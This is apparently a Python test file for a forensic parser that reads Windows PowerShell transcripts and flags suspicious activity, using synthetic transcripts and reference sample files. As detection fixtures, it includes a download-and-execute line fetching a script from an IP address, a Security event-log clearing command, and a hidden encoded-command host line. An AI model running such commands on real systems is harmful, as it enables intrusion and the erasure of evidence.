"""PowerShell transcripts. Transcripts here are SYNTHETIC (made-up users, hosts and commands in the documented layout). A real-sample check runs
when ARGUS_PSTRANSCRIPT_SAMPLES names a folder holding plaso's test_data powershell_transcript.txt and powershell_transcript_ger.txt
(downloaded in CI with pinned sha256s, never committed); header fields and commands are compared with the values plaso's own transcript test
asserts for the same files."""
import hashlib
import os
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core"), str(Path(__file__).resolve().parents[1])]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import pstranscript as T  # noqa: E402
from argus_core.engine.pstranscript_rules import run_pstranscript  # noqa: E402

STARS = "**********************"


def transcript(cmds, host="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", conf="", user="CORP\\bob", runas="CORP\\bob",
               title="Windows PowerShell transcript start", keys=("Start time", "Username", "RunAs User", "Configuration Name", "Machine",
                                                                   "Host Application", "Process ID"), end=True, invoke=False):
    vals = ("20240301101500", user, runas, conf, "WS01 (Microsoft Windows NT 10.0.19045.0)", host, "4242")
    out = [STARS, title] + [f"{k}: {v}" for k, v in zip(keys, vals)] + ["PSVersion: 5.1.19041.1682", "PSEdition: Desktop", STARS]
    for n, c in enumerate(cmds):
        if invoke:
            out += [STARS, f"Command start time: 2024030110{16 + n:02d}00", STARS]
        out += [f"PS C:\\Users\\bob> {c}", "some output", ""]
    if end:
        out += [STARS, "Windows PowerShell transcript end", "End time: 20240301103000", STARS]
    return ("\r\n".join(out) + "\r\n").encode("utf-8-sig")


def kind(d):
    return classify_head(d[:4096], len(d))["evidence_type"]


def rules(r):
    return sorted((i.data["rule"], i.severity) for i in r.items if i.kind == "finding")


class Parse(unittest.TestCase):
    def test_header_commands_and_end(self):
        d = transcript(["Get-Process", "whoami /all"], invoke=True)
        self.assertEqual(kind(d), "windows_powershell_transcript")
        x = T.parse(d)
        (s,) = x["sessions"]
        self.assertEqual((s["start"], s["end"], s["header"]["username"], s["header"]["process_id"], s["header"]["ps_version"], s["output_lines"]),
                         ("2024-03-01T10:15:00", "2024-03-01T10:30:00", "CORP\\bob", "4242", "5.1.19041.1682", 2))
        self.assertEqual([(c["command"], c["invoked"], c["prompt"]) for c in s["commands"]],
                         [("Get-Process", "2024-03-01T10:16:00", "C:\\Users\\bob"), ("whoami /all", "2024-03-01T10:17:00", "C:\\Users\\bob")])
        self.assertEqual(x["class_counts"], {"discovery": 1})

    def test_localised_header_by_position_and_utf16(self):
        d = transcript(["Get-Date"], title="Start der Windows PowerShell-Aufzeichnung",
                       keys=("Startzeit", "Benutzername", "RunAs-Benutzer", "Konfigurationsname", "Computer", "Hostanwendung", "Prozess-ID"), end=False)
        d = d.decode("utf-8-sig").encode("utf-16")
        self.assertEqual(kind(d), "windows_powershell_transcript")
        (s,) = T.parse(d)["sessions"]
        self.assertEqual((s["start"], s["end"], s["header"]["username"], s["header"]["process_id"]), ("2024-03-01T10:15:00", None, "CORP\\bob", "4242"))

    def test_continuation_lines_and_two_sessions(self):
        d = transcript(["Get-ChildItem `"]) .replace(b"some output\r\n", b">> -Recurse\r\nsome output\r\n", 1) + transcript(["Get-Date"])[3:]                 # appended to the same file: no second byte-order mark
        x = T.parse(d)
        self.assertEqual(len(x["sessions"]), 2)
        self.assertIn("-Recurse", x["sessions"][0]["commands"][0]["command"])

    def test_not_a_transcript(self):
        for d in (b"Get-Process\nGet-Service\nGet-ChildItem\n", STARS.encode() + b"\nhello\nworld\n", b"PS C:\\> dir\nfoo\n"):
            self.assertNotEqual(kind(d), "windows_powershell_transcript")
            with self.assertRaises(ValueError):
                T.parse(d)


class Rules(unittest.TestCase):
    def test_remoting_and_command_classes(self):
        d = transcript(["IEX (New-Object Net.WebClient).DownloadString('http://10.1.2.3/a.ps1')", "Clear-EventLog -LogName Security",
                        "$p = ConvertTo-SecureString 'Hunter2!' -AsPlainText -Force"],
                       host="C:\\Windows\\system32\\wsmprovhost.exe -Embedding", conf="microsoft.powershell")
        r = run_pstranscript("ev", "0" * 64, T.parse(d), False)
        self.assertEqual(rules(r), [("pstx_anti_forensics", "high"), ("pstx_download", "high"), ("pstx_in_memory_execution", "high"),
                                    ("pstx_remote_session", "medium")])
        self.assertNotIn("Hunter2!", repr([i.data for i in r.items]) + repr(T.parse(d)))
        f = next(i for i in r.items if i.data.get("rule") == "pstx_download")
        self.assertEqual((f.basis[0].locator, f.data["ips"]), ("line 13", ["10.1.2.3"]))
        self.assertEqual(r.timeline, [])

    def test_suspicious_host_command(self):
        host = "powershell.exe -NoP -W Hidden -EncodedCommand " + "A" * 40
        r = run_pstranscript("ev", "0" * 64, T.parse(transcript(["Get-Date"], host=host)), False)
        self.assertEqual(rules(r), [("pstx_suspicious_host_command", "high")])

    def test_benign_session(self):
        r = run_pstranscript("ev", "0" * 64, T.parse(transcript(["Get-Process", "Get-Service"])), False)
        self.assertEqual(rules(r), [])
        self.assertEqual(r.items[0].data["last_commands"][0]["command"], "Get-Process")


class Adversarial(unittest.TestCase):
    def test_garbage_long_lines_and_unclosed_blocks(self):
        d = transcript(["x" * 200000, "Get-Date"], end=False) + (STARS + "\r\n") .encode() * 3 + b"PS C:\\> " + b"\xff" * 1000
        x = T.parse(d)
        self.assertTrue(all(len(c["command"]) <= 303 for s in x["sessions"] for c in s["commands"]))
        run_pstranscript("ev", "0" * 64, x, True)

    def test_header_flood_is_bounded(self):
        d = (STARS + "\nWindows PowerShell transcript start\nStart time: 20240101000000\nUsername: a\n" + STARS + "\n").encode() * 3000
        x = T.parse(d)
        self.assertEqual(len(x["sessions"]), T.MAX_SESSIONS)


class Reference(unittest.TestCase):
    SHA256 = {"powershell_transcript.txt": "c17fbbedb8288c6e928192130862df847b7866991380cecb37722386b8ec8036",
              "powershell_transcript_ger.txt": "775560e9b66df9a9c6f8bfbdbf903ac85a79eb2614ce823a3c1c80abaa59a3f9"}

    def load(self, name):
        p = os.environ.get("ARGUS_PSTRANSCRIPT_SAMPLES")
        if not p:
            self.skipTest("ARGUS_PSTRANSCRIPT_SAMPLES not set")
        data = (Path(p) / name).read_bytes()
        self.assertEqual(hashlib.sha256(data).hexdigest(), self.SHA256[name])
        self.assertEqual(kind(data), "windows_powershell_transcript")
        x = T.parse(data)
        run_pstranscript("ev", "0" * 64, x, False)
        return x

    def test_english(self):
        x = self.load("powershell_transcript.txt")
        (s,) = x["sessions"]
        h = s["header"]
        self.assertEqual((s["start"], h["username"], h["runas_user"], h["machine"], h["host_application"], h["process_id"], h["ps_version"], h["ps_edition"],
                          h["compatible_versions"], h["build_version"], h["clr_version"], h["wsman_stack_version"], h["remoting_protocol_version"],
                          h["serialization_version"]),                         # plaso: event 0 values
                         ("2022-07-21T02:37:49", "MSEDGEWIN10\\IEUser", "MSEDGEWIN10\\IEUser", "MSEDGEWIN10 (Microsoft Windows NT 10.0.17763.0)",
                          "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "6456", "5.1.17763.1852", "Desktop",
                          "1.0, 2.0, 3.0, 4.0, 5.0, 5.1.17763.1852", "10.0.17763.1852", "4.0.30319.42000", "3.0", "2.3", "1.1.0.1"))
        self.assertEqual([(c["prompt"], c["command"]) for c in s["commands"]], [("C:\\Windows\\system32", "whoami")])  # plaso: "PS C:\Windows\system32> whoami"
        self.assertEqual(s["end"], "2022-07-21T02:37:59")

    def test_german(self):
        x = self.load("powershell_transcript_ger.txt")
        (s,) = x["sessions"]
        h = s["header"]
        self.assertEqual((s["start"], h["username"], h["runas_user"], h["machine"], h["process_id"], h["ps_version"]),  # plaso: event 0 values
                         ("2022-08-24T12:21:11", "DE\\User", "DE\\User", "MySystem (Microsoft Windows NT 10.0.19044.0)", "18716", "5.1.19041.1682"))
        cmds = [c["command"] for c in s["commands"]]
        for c in ("whoami", "echo $null >> filename", "ping 8.8.8.8", "Get-Content .\\myfile.txt", "ping 127.0.0.1 -n 5"):  # commands plaso lists
            self.assertIn(c, cmds)
        self.assertEqual([(c["command"], c["invoked"]) for c in s["commands"][-2:]],
                         [("ping 127.0.0.1 -n 5", "2022-08-24T12:31:14"), ("rm .\\filename", "2022-08-24T12:42:37")])


if __name__ == "__main__":
    unittest.main()
